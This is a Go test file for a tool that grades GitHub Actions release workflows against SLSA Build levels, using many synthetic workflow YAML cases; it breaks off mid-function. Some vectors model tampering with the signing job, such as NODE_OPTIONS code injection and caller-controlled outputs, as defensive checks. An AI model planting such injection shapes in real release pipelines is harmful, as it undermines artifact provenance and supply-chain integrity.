package forge

import (
	"cmp"
	"context"
	"fmt"
	"math/rand/v2"
	"path/filepath"
	"strings"
	"testing"

	"github.com/cordanaLLM/praetor/internal/util"
)

// releaseWorkflow is the path every single-workflow case writes.
const releaseWorkflow = ".github/workflows/release.yml"

const callerSigningGrant = "    permissions: {id-token: write, attestations: write}\n"

// reusableJob gives the calling job both signing writes.
func reusableJob(uses string) string {
	return "on:\n  push:\n    tags: ['v*']\njobs:\n  provenance:\n" + callerSigningGrant + "    uses: " + uses + "\n"
}

// calledWorkflow wraps steps into a single-job reusable workflow document (on: workflow_call).
func calledWorkflow(steps string) string {
	return "on:\n  workflow_call:\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n" + steps
}

// isolatedWorkflow wraps buildSteps and attestSteps into a two-job reusable workflow where
// build declares read-only contents permission and attest depends on build through needs.
func isolatedWorkflow(buildSteps, attestSteps string) string {
	return "on:\n  workflow_call:\njobs:\n" +
		"  build:\n    permissions:\n      contents: read\n    runs-on: ubuntu-latest\n    steps:\n" + buildSteps +
		"  attest:\n    needs: [build]\n    permissions:\n      contents: read\n      id-token: write\n      attestations: write\n    runs-on: ubuntu-latest\n    steps:\n" + attestSteps
}

// measure runs MeasureProvenance over a repository holding files.
func measure(t *testing.T, files map[string]string) ProvenanceMeasurement {
	t.Helper()
	got, err := MeasureProvenance(context.Background(), sbomRepo(t, files))
	if err != nil {
		t.Fatalf("MeasureProvenance: %v", err)
	}
	return got
}

// Positive: this repository's release generates provenance with this tool and signs it with
// cosign attest-blob in the job that ran the build, which is Level 2 and no more; the workflow
// says so itself (#330).
func TestMeasureProvenanceReadsTheEngineReleaseAsLevel2(t *testing.T) {
	got, err := MeasureProvenance(context.Background(), engineRoot)
	if err != nil {
		t.Fatal(err)
	}
	if got.Level != SLSABuildL2 || got.LevelWorkflow != "release-binaries.yml" || got.CosignWorkflow != "release-binaries.yml" {
		t.Fatalf("MeasureProvenance(engine) = %+v; want Level 2 and cosign, both from release-binaries.yml", got)
	}
}

// Positive and negative: each step shape measures the level the SLSA v1.0 Build track and
// GitHub's attestation documentation give it.
func TestMeasureProvenanceLevels(t *testing.T) {
	for name, tc := range provenanceLevelCases() {
		t.Run(name, func(t *testing.T) {
			got := measure(t, tc.files)
			if got.Level != tc.level {
				t.Fatalf("Level = %d (%+v); want %d", got.Level, got, tc.level)
			}
			if tc.level > 0 && got.LevelWorkflow != "release.yml" {
				t.Fatalf("LevelWorkflow = %q; want release.yml", got.LevelWorkflow)
			}
		})
	}
}

// Direct attestations lack the reusable workflow boundary even with an
// otherwise eligible download and signing sequence.
func TestMeasureProvenanceNamesDirectSigningGap(t *testing.T) {
	got := measure(t, map[string]string{releaseWorkflow: sbomJob(downloadDistStep + attestStep)})
	if got.Level != SLSABuildL2 || !strings.Contains(strings.Join(got.Uncredited, "\n"), "signing runs outside a reusable workflow") {
		t.Fatalf("direct signing = %+v, want Level 2 naming the missing reusable workflow", got)
	}
}

// provenanceLevelCases lists the single-workflow and reusable-workflow level test vectors.
func provenanceLevelCases() map[string]struct {
	files map[string]string
	level int
} {
	return map[string]struct {
		files map[string]string
		level int
	}{
		"direct attest-build-provenance is Level 2": {
			map[string]string{releaseWorkflow: sbomJob("      - uses: actions/attest-build-provenance@v4\n        with:\n          subject-path: dist/*\n")}, SLSABuildL2},
		"actions/attest in its default provenance mode is Level 2": {
			map[string]string{releaseWorkflow: sbomJob("      - uses: Actions/Attest@v4\n        with:\n          subject-path: dist/*\n")}, SLSABuildL2},
		"actions/attest with an SLSA predicate type is Level 2": {
			map[string]string{releaseWorkflow: sbomJob("      - uses: actions/attest@v4\n        with:\n          predicate-type: https://slsa.dev/provenance/v1\n          predicate-path: p.json\n")}, SLSABuildL2},
		"predicate path without type": {
			map[string]string{
				releaseWorkflow: reusableJob("./.github/workflows/build.yml"),
				".github/workflows/build.yml": isolatedWorkflow("      - run: make dist\n"+uploadDistStep,
					downloadDistStep+strings.Replace(attestStep, "attest-build-provenance@", "attest@", 1)+"          predicate-path: dist/provenance.json\n"),
			}, 0},
		"actions/attest of an SBOM is no provenance": {
			map[string]string{releaseWorkflow: sbomJob("      - uses: actions/attest@v4\n        with:\n          sbom-path: sbom.json\n")}, 0},
		"actions/attest of a custom predicate is no provenance": {
			map[string]string{releaseWorkflow: sbomJob("      - uses: actions/attest@v4\n        with:\n          predicate-type: https://example.com/test/v1\n          predicate: '{}'\n")}, 0},
		"SLSA generator called by tag is Level 3": {
			map[string]string{releaseWorkflow: reusableJob("slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@v2.1.0")}, SLSABuildL3},
		"local reusable workflow with isolated actions/attest job is Level 3": {
			map[string]string{
				releaseWorkflow:               reusableJob("./.github/workflows/build.yml"),
				".github/workflows/build.yml": isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep),
			}, SLSABuildL3},
		"local reusable workflow building and attesting in one job stays Level 2": {
			map[string]string{
				releaseWorkflow:               reusableJob("./.github/workflows/build.yml"),
				".github/workflows/build.yml": calledWorkflow("      - run: make dist\n      - uses: actions/attest-build-provenance@v4\n"),
			}, SLSABuildL2},
		"local reusable workflow signing with cosign stays Level 2": {
			map[string]string{
				releaseWorkflow:               reusableJob("./.github/workflows/build.yml"),
				".github/workflows/build.yml": calledWorkflow("      - run: cosign attest-blob --yes --type slsaprovenance1 --predicate p.json dist/a.tgz\n"),
			}, SLSABuildL2},
		"this tool's provenance signed by cosign is Level 2": {
			map[string]string{releaseWorkflow: sbomJob("      - run: |\n          go run ./cmd/standardsctl provenance \\\n            -checksums dist/checksums.txt \\\n            -out dist/p.json\n      - run: cosign attest-blob --yes --statement dist/p.json\n")}, SLSABuildL2},
		"this tool's provenance redirected and signed is Level 2": {
			map[string]string{releaseWorkflow: sbomJob("      - run: |\n          praetorctl provenance -checksums c.txt > p.json\n          cosign attest-blob --yes --statement=p.json\n")}, SLSABuildL2},
		"this tool's provenance unsigned is Level 1": {
			map[string]string{releaseWorkflow: sbomJob("      - run: ./bin/praetorctl provenance -checksums c.txt -out p.json\n")}, SLSABuildL1},
		"a cosign attestation of another file leaves the provenance unsigned": {
			map[string]string{releaseWorkflow: sbomJob("      - run: praetorctl provenance -out p.json\n      - run: cosign attest-blob --yes --statement other.json\n")}, SLSABuildL1},
		"a signature made before the provenance is written does not sign it": {
			map[string]string{releaseWorkflow: sbomJob("      - run: cosign attest-blob --yes --statement p.json\n      - run: praetorctl provenance -out p.json\n")}, SLSABuildL1},
		"a type flag on the next command is not the attestation's": {
			map[string]string{releaseWorkflow: sbomJob("      - run: |\n          cosign attest-blob --yes --predicate sbom.json\n          echo --type slsaprovenance1\n")}, 0},
		"an attestation step named only in a comment does not run": {
			map[string]string{releaseWorkflow: sbomJob("      - run: echo ok # cosign attest --type slsaprovenance1\n")}, 0},
		"a reusable workflow nobody calls is not measured on its own": {
			map[string]string{".github/workflows/build.yml": calledWorkflow("      - uses: actions/attest-build-provenance@v4\n")}, 0},
	}
}

// attestStep is GitHub's attestation action over the release archives.
const (
	signerPin        = "0123456789abcdef0123456789abcdef01234567"
	attestStep       = "      - uses: actions/attest-build-provenance@" + signerPin + "\n        with:\n          subject-path: dist/*.tar.gz\n"
	uploadDistStep   = "      - uses: actions/upload-artifact@v7\n        with:\n          name: dist\n          path: dist\n"
	downloadDistStep = "      - uses: actions/download-artifact@" + signerPin + "\n        with:\n          name: dist\n          path: dist\n"
)

// buildsInTheCallerRelease builds and uploads the archives in its own job, then has the
// reusable workflow attest.yml attest them.
const buildsInTheCallerRelease = "on:\n  push:\n    tags: ['v*']\njobs:\n" +
	"  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make dist\n" + uploadDistStep +
	"  attest:\n    needs: [build]\n    uses: ./.github/workflows/attest.yml\n"

// isolationProvenanceCase describes one reusable-workflow Level 3 isolation test vector.
type isolationProvenanceCase struct {
	caller, reusable string
	extraFiles       map[string]string
	level            int
	reason           string
}

// A reusable workflow of this repository reaches SLSA Build Level 3 only when provenance
// signing runs in an isolated attestation job with no build or user run steps, over artefacts
// produced by a least-privilege build job of that same reusable workflow (SLSA
// v1.0/v1.1 Build L3, Provenance is Unforgeable).
func TestMeasureProvenanceIsolatesLevel3SigningFromBuild(t *testing.T) {
	groups := []map[string]isolationProvenanceCase{
		level3HistoricalIsolationCases(),
		level3SignerShapeCases(),
		level3LiteralTransferCases(),
		level3SharedJobNegativeCases(),
		level3ArtifactSourceNegativeCases(),
		level3OutputNegativeCases(),
		level3PermissionNegativeCases(),
		level3SigningGrantCases(),
		level3SiblingRaceNegativeCases(),
		level3OutputOriginCases(),
		level3SelectionCases(),
		level3TransferPathCases(),
		level3CollisionBoundCases(),
		level3LocalActionCases(),
		level3BuildStepCases(),
		level3RunnerAndPinCases(),
		level3UploadCases(),
	}
	for i := 0; i < len(groups); i++ {
		for name, tc := range groups[i] {
			t.Run(name, func(t *testing.T) { assertIsolationCase(t, tc) })
		}
	}
}

// level3RunnerAndPinCases checks both jobs and every action holding the signing grant.
func level3RunnerAndPinCases() map[string]isolationProvenanceCase {
	const build = "      - run: make dist\n" + uploadDistStep
	const sign = "attestation job requires a GitHub-hosted runner"
	const upload = "upload job requires a GitHub-hosted runner"
	const pin = "attestation job requires a full commit SHA for actions/"
	base := isolatedWorkflow(build, downloadDistStep+attestStep)
	runners := func(uploader, signer string) string {
		first := strings.Replace(base, "runs-on: ubuntu-latest", "runs-on: "+uploader, 1)
		return strings.Replace(first, "attestations: write\n    runs-on: ubuntu-latest", "attestations: write\n    runs-on: "+signer, 1)
	}
	ref := func(action, ref string) string {
		return strings.Replace(base, action+"@"+signerPin, action+"@"+ref, 1)
	}
	return map[string]isolationProvenanceCase{
		"shared persistent runner":  {reusable: runners("self-hosted", "self-hosted"), level: SLSABuildL2, reason: sign},
		"self-hosted signer":        {reusable: runners("ubuntu-latest", "self-hosted"), level: SLSABuildL2, reason: sign},
		"self-hosted uploader":      {reusable: runners("self-hosted", "ubuntu-latest"), level: SLSABuildL2, reason: upload},
		"custom uploader":           {reusable: runners("ubuntu-24.04-private", "ubuntu-latest"), level: SLSABuildL2, reason: upload},
		"custom signer":             {reusable: runners("ubuntu-latest", "pool"), level: SLSABuildL2, reason: sign},
		"mixed labels":              {reusable: runners("[ubuntu-latest, self-hosted]", "ubuntu-latest"), level: SLSABuildL2, reason: upload},
		"runner group":              {reusable: runners("ubuntu-latest", "{group: local, labels: ubuntu-latest}"), level: SLSABuildL2, reason: sign},
		"runner expression":         {reusable: runners("ubuntu-latest", "${{ inputs.runner }}"), level: SLSABuildL2, reason: sign},
		"missing runner":            {reusable: strings.Replace(base, "    runs-on: ubuntu-latest\n", "", 1), level: SLSABuildL2, reason: upload},
		"hosted runners":            {reusable: runners("[ubuntu-24.04]", "macos-15"), level: SLSABuildL3},
		"hosted windows signer":     {reusable: runners("ubuntu-22.04-arm", "windows-2025"), level: SLSABuildL3},
		"hosted windows uploader":   {reusable: runners("windows-2025", "ubuntu-22.04-arm"), level: SLSABuildL2, reason: "upload job requires the default bash shell"},
		"single label lists":        {reusable: runners("[ubuntu-latest]", "[macos-latest]"), level: SLSABuildL3},
		"expression in runner list": {reusable: runners("[ubuntu-latest, '${{ inputs.label }}']", "[ubuntu-latest]"), level: SLSABuildL2, reason: upload},
		"empty runner list":         {reusable: runners("[]", "[ubuntu-latest]"), level: SLSABuildL2, reason: upload},
		"download main":             {reusable: ref("download-artifact", "main"), level: SLSABuildL2, reason: pin + "download-artifact"},
		"signing branch":            {reusable: ref("attest-build-provenance", "release/next"), level: SLSABuildL2, reason: pin + "attest-build-provenance"},
		"signing tag":               {reusable: ref("attest-build-provenance", "v4"), level: SLSABuildL2, reason: pin + "attest-build-provenance"},
		"later short pin":           {reusable: base + strings.Replace(attestStep, signerPin, signerPin[:7], 1), level: SLSABuildL2, reason: pin + "attest-build-provenance"},
	}
}

// level3UploadCases exercises implicit names, exact matching and sibling calls.
func level3UploadCases() map[string]isolationProvenanceCase {
	const build = "      - run: make dist\n"
	const match = "download requires one matching upload from a direct needs job"
	base := isolatedWorkflow(build+uploadDistStep, downloadDistStep+attestStep)
	unnamed := strings.Replace(uploadDistStep, "          name: dist\n", "", 1)
	download := strings.Replace(downloadDistStep, "name: dist", "name: artifact", 1)
	caller := reusableJob("./.github/workflows/attest.yml") + "  sibling:\n    uses: ./.github/workflows/sibling.yml\n"
	const nested = "on: workflow_call\njobs:\n  nested:\n    uses: ./.github/workflows/other.yml\n"
	return map[string]isolationProvenanceCase{
		"first action before upload": {reusable: isolatedWorkflow("      - uses: org/first@v1\n      - uses: org/second@v2\n"+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: `build job imports cannot be ruled out for "org/first"`},
		"default artifact name":      {reusable: isolatedWorkflow(build+unnamed, download+attestStep), level: SLSABuildL3},
		"default name differs":       {reusable: isolatedWorkflow(build+unnamed, downloadDistStep+attestStep), level: SLSABuildL2, reason: match},
		"case differs":               {reusable: strings.Replace(base, "name: dist", "name: Dist", 1), level: SLSABuildL2, reason: match},
		"case matches exactly":       {reusable: strings.ReplaceAll(base, "name: dist", "name: Dist"), level: SLSABuildL3},
		"nested call in sibling reusable": {
			caller: caller, reusable: base, level: SLSABuildL2, reason: "another caller job may upload",
			extraFiles: map[string]string{".github/workflows/sibling.yml": nested, ".github/workflows/other.yml": calledWorkflow(uploadDistStep)}},
	}
}

// TestMeasureProvenanceSkippedSigner requires live evidence in the reusable workflow.
func TestMeasureProvenanceSkippedSigner(t *testing.T) {
	base := isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep)
	cases := map[string]string{
		"signer job if false":    strings.Replace(base, "    needs:", "    if: false\n    needs:", 1),
		"signer step if false":   strings.Replace(base, attestStep, strings.Replace(attestStep, "        with:", "        if: false\n        with:", 1), 1),
		"nested signer if false": "on: workflow_call\njobs:\n  sign:\n    if: false\n    uses: slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@v2.1.0\n",
	}
	for name, workflow := range cases {
		t.Run(name, func(t *testing.T) {
			got := measure(t, map[string]string{releaseWorkflow: reusableJob("./.github/workflows/sign.yml"), ".github/workflows/sign.yml": workflow})
			if got.Level != 0 || got.LevelWorkflow != "" || len(got.Uncredited) != 0 {
				t.Fatalf("skipped signer supplied evidence: %+v", got)
			}
		})
	}
}

// TestMeasureProvenanceUploaderActions checks the first possible import before upload.
func TestMeasureProvenanceUploaderActions(t *testing.T) {
	cases := []struct {
		action, inputs string
		allowed        bool
	}{
		{"Swatinem/rust-cache@v2", "", false},
		{"gradle/actions/setup-gradle@v4", "", false},
		{"astral-sh/setup-uv@v6", "", false},
		{"ruby/setup-ruby@v1", "bundler-cache: true", false},
		{"dawidd6/action-download-artifact@v6", "", false},
		{"actions/download-artifact@v8", "", false},
		{"goreleaser/goreleaser-action@v7", "args: build", false},
		{"actions/setup-unknown@v1", "cache: false", false},
		{"actions/checkout@v7", "", true},
		{"actions/setup-go@v7", "cache: false", true},
		{"actions/setup-go@v7", "", false},
		{"actions/setup-go@v7", "cache: false, CACHE: true", false},
		{"actions/setup-node@v6", "package-manager-cache: false", true},
		{"actions/setup-node@v6", "package-manager-cache: false, cache: npm", false},
		{"actions/setup-node@v6", "cache: false", false},
	}
	for i := 0; i < len(cases); i++ {
		tc := cases[i]
		t.Run(tc.action+" "+tc.inputs, func(t *testing.T) {
			steps := "      - uses: " + tc.action + "\n        with: {" + tc.inputs + "}\n      - run: make dist\n" + uploadDistStep
			want := isolationProvenanceCase{reusable: isolatedWorkflow(steps, downloadDistStep+attestStep), level: SLSABuildL3}
			if !tc.allowed {
				action, _, _ := strings.Cut(tc.action, "@")
				want.level, want.reason = SLSABuildL2, fmt.Sprintf("build job imports cannot be ruled out for %q", action)
			}
			assertIsolationCase(t, want)
		})
	}
}

// level3SignerShapeCases checks what can run with the signing identity.
func level3SignerShapeCases() map[string]isolationProvenanceCase {
	const build = "      - run: make dist\n" + uploadDistStep
	const matrix = "strategy: {matrix: {os: [linux, mac]}}"
	const env = "env: {NODE_OPTIONS: '--require ./dist/init.js'}"
	base := isolatedWorkflow(build, downloadDistStep+attestStep)
	signer := func(field string) string {
		return strings.Replace(base, "    needs:", "    "+field+"\n    needs:", 1)
	}
	sibling := func(perms string) string {
		return base + "  publish:\n    permissions: " + perms + "\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo publish\n"
	}
	extra := func(action string) string {
		return isolatedWorkflow(build, "      - uses: "+action+"\n"+downloadDistStep+attestStep)
	}
	generic := strings.Replace(base, "attest-build-provenance@", "attest@", 1)
	predicate := generic + "          predicate-type: https://slsa.dev/provenance/v1\n"
	caller := strings.Replace(reusableJob("./.github/workflows/attest.yml"), "    uses:", "    "+matrix+"\n    uses:", 1)
	return map[string]isolationProvenanceCase{
		"cosign instead of provenance action":  {reusable: isolatedWorkflow(build, downloadDistStep+"      - run: cosign attest-blob --type slsaprovenance1 --predicate p.json dist/a.tgz\n"), level: SLSABuildL2, reason: "signing requires a GitHub provenance action"},
		"generic provenance action":            {reusable: generic, level: SLSABuildL3},
		"other job read only":                  {reusable: sibling("read-all"), level: SLSABuildL3},
		"other job holds id-token":             {reusable: sibling("{id-token: write}"), level: SLSABuildL2, reason: "job publish grants id-token: write"},
		"other job holds attestations":         {reusable: sibling("{attestations: write}"), level: SLSABuildL2, reason: "job publish grants attestations: write"},
		"other job omits permissions":          {reusable: strings.Replace(sibling("{}"), "    permissions: {}\n", "", 1), level: SLSABuildL2, reason: "job publish declares no permissions block"},
		"other job dynamic permission level":   {reusable: sibling("{contents: '${{ inputs.level }}'}"), level: SLSABuildL2, reason: "job publish permissions"},
		"other job mixed case grant":           {reusable: sibling("{ID-TOKEN: WRITE}"), level: SLSABuildL2, reason: "job publish grants id-token: write"},
		"other job invalid signing level":      {reusable: sibling("{id-token: maybe}"), level: SLSABuildL2, reason: "job publish permissions"},
		"other job permissions unknown":        {reusable: sibling("${{ inputs.permissions }}"), level: SLSABuildL2, reason: "job publish permissions"},
		"workflow permissions unknown":         {reusable: "permissions: ${{ inputs.permissions }}\n" + base, level: SLSABuildL2, reason: "workflow-level permissions do not"},
		"signer container":                     {reusable: signer("container: alpine"), level: SLSABuildL2, reason: "attestation job declares a container"},
		"signer services":                      {reusable: signer("services: {db: {image: redis}}"), level: SLSABuildL2, reason: "attestation job declares services"},
		"signer matrix":                        {reusable: signer(matrix), level: SLSABuildL2, reason: "attestation job uses a matrix"},
		"caller matrix":                        {caller: caller, reusable: base, level: SLSABuildL2, reason: "calling job uses a matrix"},
		"signer env":                           {reusable: signer(env), level: SLSABuildL2, reason: "attestation job declares env"},
		"workflow env":                         {reusable: env + "\n" + base, level: SLSABuildL2, reason: "reusable workflow declares env"},
		"download env":                         {reusable: strings.Replace(base, "download-artifact@"+signerPin, "download-artifact@"+signerPin+"\n        "+env, 1), level: SLSABuildL2, reason: "attestation job step declares env"},
		"attest env":                           {reusable: generic + "        " + env + "\n", level: SLSABuildL2, reason: "attestation job step declares env"},
		"checkout alone":                       {reusable: extra("actions/checkout@v7"), level: SLSABuildL2, reason: "attestation job runs actions/checkout"},
		"checkout with pathless download":      {reusable: isolatedWorkflow(build, "      - uses: actions/checkout@v7\n"+strings.Replace(downloadDistStep, "          path: dist\n", "", 1)+attestStep), level: SLSABuildL2, reason: "attestation job runs actions/checkout"},
		"SBOM action":                          {reusable: extra("actions/attest-sbom@v4"), level: SLSABuildL2, reason: "attestation job runs actions/attest-sbom"},
		"signer cache":                         {reusable: extra("actions/cache@v5"), level: SLSABuildL2, reason: "attestation job runs actions/cache"},
		"signer setup cache":                   {reusable: extra("actions/setup-go@v6\n        with: {cache: true}"), level: SLSABuildL2, reason: "attestation job runs actions/setup-go"},
		"signer buildx cache":                  {reusable: extra("docker/setup-buildx-action@v3\n        with: {cache-from: type=gha}"), level: SLSABuildL2, reason: "attestation job runs docker/setup-buildx-action"},
		"build supplied predicate file":        {reusable: predicate + "          predicate-path: dist/provenance.json\n", level: SLSABuildL2, reason: "attestation specifies predicate-path"},
		"build supplied inline predicate":      {reusable: predicate + "          predicate: '{}'\n", level: SLSABuildL2, reason: "attestation specifies predicate"},
		"predicate input case variant":         {reusable: generic + "          PREDICATE-PATH: dist/p.json\n", level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"first failure precedes subject error": {reusable: signer("container: alpine") + "          subject-digest: sha256:abc\n", level: SLSABuildL2, reason: "attestation job declares a container"},
	}
}

// level3LiteralTransferCases checks that a direct dependency owns the only matching upload.
func level3LiteralTransferCases() map[string]isolationProvenanceCase {
	const build = "      - run: make dist\n" + uploadDistStep
	const dynamic = "name: ${{ needs.build.outputs.name }}"
	sign := func(steps string) string { return isolatedWorkflow(build, steps) }
	download := func(input string) string {
		return sign("      - uses: actions/download-artifact@" + signerPin + "\n        with: {" + input + "}\n" + attestStep)
	}
	base := sign(downloadDistStep + attestStep)
	output := strings.Replace(base, "    steps:", "    outputs: {name: '${{ steps.build.outputs.artifact }}'}\n    steps:", 1)
	output = strings.Replace(output, "      - run: make dist", "      - id: build\n        run: |\n          make dist\n          echo \"artifact=dist\" >> \"$GITHUB_OUTPUT\"", 1)
	const other = "  other:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n      - run: make dist\n"
	foreign := strings.Replace(strings.Replace(output, uploadDistStep, "", 1), "[build]", "[build, other]", 1) + other + uploadDistStep
	indirect := strings.Replace(base, "[build]", "[other]", 1) + strings.Replace(other, "    permissions:", "    needs: build\n    permissions:", 1)
	byOutput := func(wf string) string {
		return strings.Replace(wf, downloadDistStep, strings.Replace(downloadDistStep, "name: dist", dynamic, 1), 1)
	}
	return map[string]isolationProvenanceCase{
		"exporter does not own upload":            {reusable: byOutput(foreign), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"exporter only transitively needed":       {reusable: byOutput(strings.Replace(output, "[build]", "[other]", 1) + strings.Replace(other, "    permissions:", "    needs: build\n    permissions:", 1)), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"literal upload only transitively needed": {reusable: indirect, level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"only dynamic upload":                     {reusable: strings.Replace(base, "name: dist", dynamic, 1), level: SLSABuildL2, reason: `build job imports cannot be ruled out for "actions/upload-artifact"`},
		"duplicate literal upload":                {reusable: isolatedWorkflow(build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"colliding dynamic upload":                {reusable: isolatedWorkflow(build+strings.Replace(uploadDistStep, "name: dist", "name: d${{ inputs.suffix }}", 1), downloadDistStep+attestStep), level: SLSABuildL2, reason: `build job imports cannot be ruled out for "actions/upload-artifact"`},
		"conditional download":                    {reusable: sign(strings.Replace(downloadDistStep, "        with:", "        if: false\n        with:", 1) + attestStep), level: SLSABuildL2, reason: "download must run unconditionally"},
		"failed download ignored":                 {reusable: sign(strings.Replace(downloadDistStep, "        with:", "        continue-on-error: true\n        with:", 1) + attestStep), level: SLSABuildL2, reason: "download must run unconditionally"},
		"producer matrix":                         {reusable: strings.Replace(base, "  build:\n", "  build:\n    strategy: {matrix: {os: [linux, mac]}}\n", 1), level: SLSABuildL2, reason: `upload job declares "strategy"`},
		"sibling mixed case upload name":          {reusable: base + other + strings.Replace(uploadDistStep, "name: dist", "NAME: dist", 1), level: SLSABuildL2, reason: `build job imports cannot be ruled out for "actions/upload-artifact"`},
		"sibling literal collision":               {reusable: base + other + uploadDistStep, level: SLSABuildL2, reason: "download requires one matching upload from a direct needs job"},
		"sibling disjoint upload":                 {reusable: base + other + strings.Replace(uploadDistStep, "name: dist", "name: docs", 1), level: SLSABuildL3},
		"no download":                             {reusable: sign(attestStep), level: SLSABuildL2, reason: "attestation requires one earlier download"},
		"download too late":                       {reusable: sign(attestStep + downloadDistStep), level: SLSABuildL2, reason: "attestation requires one earlier download"},
		"second download after signing":           {reusable: sign(downloadDistStep + attestStep + downloadDistStep), level: SLSABuildL2, reason: "attestation job downloads more than one artefact"},
		"no download path":                        {reusable: download("name: dist"), level: SLSABuildL2, reason: "download requires a literal path"},
		"parent download path":                    {reusable: download("name: dist, path: stage/../dist"), level: SLSABuildL2, reason: "download requires a literal path"},
		"glob download path":                      {reusable: download("name: dist, path: 'dist/*'"), level: SLSABuildL2, reason: "download requires a literal path"},
		"download via ids":                        {reusable: download("name: dist, path: dist, artifact-ids: 42"), level: SLSABuildL2, reason: "download permits only name and path"},
		"download via other repo":                 {reusable: download("name: dist, path: dist, repository: other/repo"), level: SLSABuildL2, reason: "download permits only name and path"},
		"download name with pattern":              {reusable: download("name: dist, path: dist, pattern: 'dist*'"), level: SLSABuildL2, reason: "download permits only name and path"},
		"subject digest beside path":              {reusable: base + "          subject-digest: sha256:abc\n", level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"second attestation outside download":     {reusable: base + strings.Replace(attestStep, "dist/", "dist2/", 1), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"second attestation inside download":      {reusable: base + attestStep, level: SLSABuildL3},
	}
}

// level3OutputOriginCases rejects output-based handoffs even when a build set the output.
func level3OutputOriginCases() map[string]isolationProvenanceCase {
	digest := func(step, key string) string {
		return digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.build.outputs."+key+" }}\n",
			"      - id: build\n        "+step+"\n", "${{ needs.build.outputs.digest }}")
	}
	const script = "run: |\n          go build ./...\n          echo \"digest=${{ inputs.digest }}\" >> \"$GITHUB_OUTPUT\""
	const docker = "uses: docker/build-push-action@v7"
	const hash = "run: |\n          go build -o dist/app ./cmd/app\n          echo \"sum=sha256:$(sha256sum dist/app | cut -d' ' -f1)\" >> \"$GITHUB_OUTPUT\""
	named := func(value string) string {
		base := isolatedWorkflow("      - id: build\n        run: |\n          make dist\n"+
			"          echo \"artifact="+value+"\" >> \"$GITHUB_OUTPUT\"\n"+uploadDistStep,
			strings.Replace(downloadDistStep, "name: dist", "name: ${{ needs.build.outputs.name }}", 1)+attestStep)
		return strings.Replace(base, "    steps:", "    outputs:\n      name: ${{ steps.build.outputs.artifact }}\n    steps:", 1)
	}
	caller := strings.Replace(buildsInTheCallerRelease, "name: dist", "name: caller-dist", 1)
	withUpload := func(name string) string {
		return strings.Replace(named("dist"), uploadDistStep, uploadDistStep+strings.Replace(uploadDistStep, "name: dist", "name: "+name, 1), 1)
	}
	otherBuild := strings.Replace(named("dist"), "needs: [build]", "needs: [build, other]", 1) +
		"  other:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n      - run: make dist\n" + uploadDistStep
	return map[string]isolationProvenanceCase{
		"caller digest written by build":   {reusable: digest(script, "digest"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"indirect digest written by build": {reusable: digest(strings.Replace(script, "${{ inputs.digest }}", "$DIGEST", 1), "digest"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"unwritten key on build":           {reusable: digest(script, "other"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"wrong action output":              {reusable: digest(docker, "metadata"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"build action digest key":          {reusable: digest(docker, "digest"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"hash of built file":               {reusable: digest(hash, "sum"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"hash of unrelated file":           {reusable: digest(strings.Replace(hash, "sha256sum dist/app", "sha256sum other", 1), "sum"), level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"output selects caller upload":     {caller: caller, reusable: named("caller-dist"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output selects own upload":        {caller: caller, reusable: named("dist"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output selects duplicate uploads": {reusable: withUpload("dist"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output may select dynamic upload": {reusable: withUpload("d${{ matrix.os }}"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output collides with other build": {reusable: otherBuild, level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output collides with caller":      {caller: buildsInTheCallerRelease, reusable: named("dist"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output selects one of two names":  {reusable: withUpload("logs"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output lacks matching upload":     {reusable: named("another"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"output reused as upload name":     {reusable: strings.Replace(named("dist"), "name: dist", "name: ${{ steps.build.outputs.artifact }}", 1), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"duplicate output write":           {reusable: named("dist\" >> \"$GITHUB_OUTPUT\"\n          echo \"artifact=dist"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
		"distinct output keys":             {reusable: named("dist\" >> \"$GITHUB_OUTPUT\"\n          echo \"other=logs"), level: SLSABuildL2, reason: "download requires a literal artefact name"},
	}
}

// level3SelectionCases covers ambiguous selectors and unread upstream calls.
func level3SelectionCases() map[string]isolationProvenanceCase {
	upload := strings.Replace(uploadDistStep, "name: dist", "name: dist-linux", 1)
	download := strings.Replace(downloadDistStep, "name: dist", "pattern: dist-*", 1)
	base := isolatedWorkflow("      - run: make dist\n"+upload, download+attestStep)
	ids := strings.Replace(base, "pattern: dist-*", "pattern: dist-*\n          artifact-ids: ${{ inputs.ids }}", 1)
	prep := strings.Replace(isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep), "needs: [build]", "needs: [build, prep]", 1) + "  prep:\n    permissions: {}\n"
	return map[string]isolationProvenanceCase{
		"ids override pattern":     {reusable: ids, level: SLSABuildL2, reason: "download requires a literal artefact name"},
